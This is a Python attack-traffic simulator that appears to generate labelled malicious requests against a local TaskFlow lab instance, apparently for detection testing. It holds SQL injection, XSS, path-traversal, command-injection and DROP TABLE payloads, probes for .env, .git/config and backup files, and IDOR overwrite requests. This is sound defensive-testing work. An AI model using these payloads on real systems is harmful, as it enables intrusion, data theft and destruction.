"""Suspicious API request simulator: injection payloads, admin probing, IDOR and
endpoint enumeration against your own TaskFlow instance.

    python -m attack_sim.web_attacks --source-ip 127.0.0.77 --requests 40
"""
from __future__ import annotations

import argparse
import random
import time

from .common import TaskFlowClient, default_target, sim_session

PAYLOADS = [
    ("q", "' OR 1=1 --"), ("q", "1 UNION SELECT username, password_hash FROM users"), ("q", "admin'--"),
    ("q", "<script>alert(document.cookie)</script>"), ("q", "<img src=x onerror=alert(1)>"),
    ("q", "../../../../etc/passwd"), ("q", "..\\..\\windows\\win.ini"), ("q", "test; cat /etc/passwd"),
    ("q", "$(whoami)"), ("q", "{{7*7}}"), ("q", "1; DROP TABLE notes"), ("q", "' AND sleep(5) --"),
]
PROBE_PATHS = ["/api/admin/users", "/api/admin/users/1/toggle", "/api/internal/blocklist", "/api/.env", "/api/config",
               "/api/backup.zip", "/api/v1/users", "/api/debug", "/api/phpmyadmin", "/api/wp-login.php",
               "/api/.git/config", "/api/server-status", "/api/actuator/health", "/api/graphql", "/api/swagger.json"]


def run(source_ip: str = "127.0.0.77", requests_n: int = 40, rate: float = 4.0, base: str | None = None,
        scenario: str = "web_attack", label: str = "web_attack", login_first: bool = True,
        keep_alive: bool = False) -> dict:
    base = base or default_target()
    c = TaskFlowClient(base, source_ip, keep_alive=keep_alive, agent="tool")
    codes: dict[int, int] = {}
    with sim_session(scenario, label, source_ip):
        if login_first:
            user = f"probe{random.randint(1000, 9999)}"
            c.register(user, f"{user}@lab.local", "Probe12345")
            c.login(user, "Probe12345")
        for i in range(requests_n):
            kind = i % 4
            try:
                if kind in (0, 1):
                    k, v = random.choice(PAYLOADS)
                    r = c.get("/api/search", params={k: v})
                elif kind == 2:
                    r = c.get(random.choice(PROBE_PATHS))
                else:
                    r = c.send("PUT", f"/api/notes/{random.randint(1, 50)}", {"title": "pwned"})  # IDOR attempt
                codes[r.status_code] = codes.get(r.status_code, 0) + 1
            except Exception:
                codes[-1] = codes.get(-1, 0) + 1
            time.sleep(1.0 / rate if rate > 0 else 0)
    return {"source_ip": source_ip, "requests": requests_n, "responses": codes}


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--source-ip", default="127.0.0.77")
    ap.add_argument("--requests", type=int, default=40)
    ap.add_argument("--rate", type=float, default=4.0)
    ap.add_argument("--target", default=None)
    a = ap.parse_args()
    print(run(a.source_ip, a.requests, a.rate, a.target))
